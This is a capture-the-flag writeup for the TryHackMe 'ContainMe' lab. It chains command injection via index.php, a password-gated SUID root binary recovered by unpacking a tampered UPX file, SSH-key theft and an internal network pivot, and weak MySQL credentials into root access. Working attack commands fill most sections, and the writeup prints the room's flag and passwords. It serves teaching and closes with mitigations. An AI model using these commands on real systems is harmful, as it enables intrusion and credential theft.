# ContainMe — TryHackMe Writeup

> **Room:** ContainMe
> **Target:** `10.49.164.13`
> **Difficulty:** Medium
> **Skills:** Command injection, UPX/binary analysis, SUID privesc, LXC/LXD pivoting, password reuse
> **Flag:** `THM{_Y0U_F0UND_TH3_C0NTA1N3RS_}`

---

## 0. TL;DR

```
Web command injection (index.php ?path=)        → RCE as www-data on host1
UPX-packed SUID binary /usr/.../crypt (pw: mike) → root on host1
mike's SSH key + internal net sweep             → pivot to host2 (172.16.20.6)
weak MySQL creds mike:password → accounts.users  → root password bjsig4868fgjjeog
su root → unzip /root/mike.zip (pw reuse)        → THM{_Y0U_F0UND_TH3_C0NTA1N3RS_}
```

The room name and "*Look beyond the horizon*" are the hints: you land inside a
container (`host1.lxd`) and must pivot across an internal network to a **second
container** (`host2`) to finish.

---

## 1. Recon

```bash
nmap -sV -sC --top-ports 100 -Pn 10.49.164.13
```

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))  — "Apache2 Ubuntu Default Page"
```

The default page is a decoy. `index.php` exists (PHP enabled) and differs from
`index.html` — it prints a directory listing plus a comment:

```html
<pre>
total 28K
...
-rw-r--r-- 1 root root 154 Jul 16 2021 index.php
-rw-r--r-- 1 root root  20 Jul 15 2021 info.php
</pre>
<!--  where is the path ?  -->
```

`info.php` is a full `phpinfo()` — it leaks the hostname **`host1.lxd`**,
`www-data(33)`, and confirms we're inside an LXC/LXD container.

---

## 2. Command Injection → www-data on host1

The "*where is the path?*" comment points at a `path` GET parameter that is fed
straight into a shell:

```bash
curl -s "http://10.49.164.13/index.php?path=/etc;id"
# ... directory listing of /etc ...
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The value is concatenated into an `ls` command with no sanitisation, so `;cmd`
gives arbitrary RCE. A tiny helper keeps things tidy:

```bash
R(){ curl -s -G "http://10.49.164.13/index.php" \
        --data-urlencode "path=/x;$1" | sed 's/<[^>]*>//g'; }
R 'id; hostname; ip -br a'
```

```
host1
eth0  192.168.250.10/24     (→ LXD host 192.168.250.1)
eth1  172.16.20.2/24        (private link, no gateway)
```

Two NICs — `eth1` on `172.16.20.0/24` with no gateway is the "horizon".

---

## 3. Looting the SUID Binary

`/home/mike/1cryptupx` is world-readable and executable. The name screams
**crypt + UPX**. Exfiltrate it (base64 over the injection) and analyse:

```bash
file 1cryptupx          # ELF 64-bit MSB *unknown arch*  (header tampered!)
strings 1cryptupx | grep UPX!     # UPX 3.96
```

The ELF header has `EI_DATA` flipped to `02` (MSB) to break `file`/`upx`.
Fix byte 5 → `01`, then unpack:

```bash
printf '\x01' | dd of=1cryptupx bs=1 seek=5 count=1 conv=notrunc
upx -d -o unpacked.bin 1cryptupx
```

### Reversing `main` (radare2)

```
cmp ebx, 2                              ; argc == 2 ?
lea rsi, "-h"  ...  "You wish!"         ; the -h easter egg
lea rsi, "$2b$15$TXl.yuAF49958vsn1dqPfe"          ; bcrypt SALT
call crypt(argv[1], salt)
lea rsi, "$2b$15$TXl.yuAF49958vsn1dqPfeR9YpyBuWAZrm/dTG5vuG6m3kJkMXWm6"  ; stored hash
call strcmp
jne  "Unable to decompress."            ; wrong password
call setresuid(0,0,0)
exec "/bin/bash"                        ; SUCCESS → shell
```

So it's a password-gated shell: supply `argv[1]`, it bcrypts it (cost **15**)
and compares to a stored hash; on a match it `setresuid(0,0,0)` and spawns bash.

The whole Hamlet *"To be, or not to be"* soliloquy is embedded in `.rodata` —
a **decoy** to send you cracking cost-15 bcrypt forever. It isn't the password.

### The SUID copy

```bash
R 'find / -perm -4000 -type f 2>/dev/null'
# -rwsr-xr-x 1 root root /usr/share/man/zh_TW/crypt     ← same md5 as 1cryptupx
```

The identical binary is installed **SUID root** hidden in a man-page directory.
Correct password ⇒ **root shell**.

---

## 4. Privesc → root on host1

The password is simply **`mike`** (the owning user). Because the binary spawns
an interactive `/bin/bash`, we feed commands on stdin:

```bash
R 'echo "id; cat /etc/shadow" | /usr/share/man/zh_TW/crypt mike'
# uid=0(root) gid=33(www-data) groups=33(www-data)
```

Reusable root-exec helper (base64 to survive the HTTP/shell layers):

```bash
root(){ B=$(printf '%s' "$1"|base64|tr -d '\n');
  curl -s -G http://10.49.164.13/index.php \
    --data-urlencode "path=/x;printf 'echo %s|base64 -d|bash\nexit\n' $B | /usr/share/man/zh_TW/crypt mike" \
    | sed 's/<[^>]*>//g'; }
root 'id; ls -la /root'
```

---

## 5. Pivot → host2 (172.16.20.6)

As root we grab mike's private key and sweep the internal network:

```bash
root 'cat /home/mike/.ssh/id_rsa'            # RSA private key
root 'for i in $(seq 1 15); do ping -c1 -W1 172.16.20.$i >/dev/null 2>&1 \
        && echo UP 172.16.20.$i; done'
# UP 172.16.20.2   (self)
# UP 172.16.20.6   ← host2
```

SSH into host2 as **mike** using that key (through host1):

```bash
root 'cp /home/mike/.ssh/id_rsa /tmp/k; chmod 600 /tmp/k;
      ssh -i /tmp/k -o StrictHostKeyChecking=no mike@172.16.20.6 "id; hostname"'
# uid=1001(mike)  host2
```

---

## 6. host2: Weak MySQL creds → root

Enumeration shows **MySQL on 127.0.0.1:3306** and nothing else interesting.
Default/weak creds `mike:password` get us in:

```sql
mysql -umike -ppassword
> show databases;        -- accounts
> use accounts; select * from users;
+-------+--------------------+
| login | password           |
+-------+--------------------+
| root  | bjsig4868fgjjeog   |
| mike  | WhatAreYouDoingHere|
+-------+--------------------+
```

Plaintext **root** password → `su root`:

```bash
su root            # password: bjsig4868fgjjeog
# uid=0(root) gid=0(root) groups=0(root)
```

---

## 7. The Flag

```bash
ls /root                 # mike.zip
unzip -P WhatAreYouDoingHere mike.zip   # password reuse (mike's DB password)
cat mike
```

```
THM{_Y0U_F0UND_TH3_C0NTA1N3RS_}
```

---

## Lessons / Mitigations

- **Never** pass user input into a shell (`index.php?path=`). Use safe APIs / strict allow-lists.
- A SUID binary that authenticates with an embedded hash is still a SUID-root shell — one guessable password = instant root. Don't ship custom SUID "auth" tools.
- UPX packing + a corrupted ELF header is trivial obfuscation; it does not protect secrets.
- No password reuse: the DB root password and the zip password were reused for `su` and the archive.
- Segment and least-privilege internal networks — the second container was reachable and trusted mike's key.

---

*Chain: command injection → binary RE → SUID root → key-based pivot → password reuse → root. Two containers, one flag.*
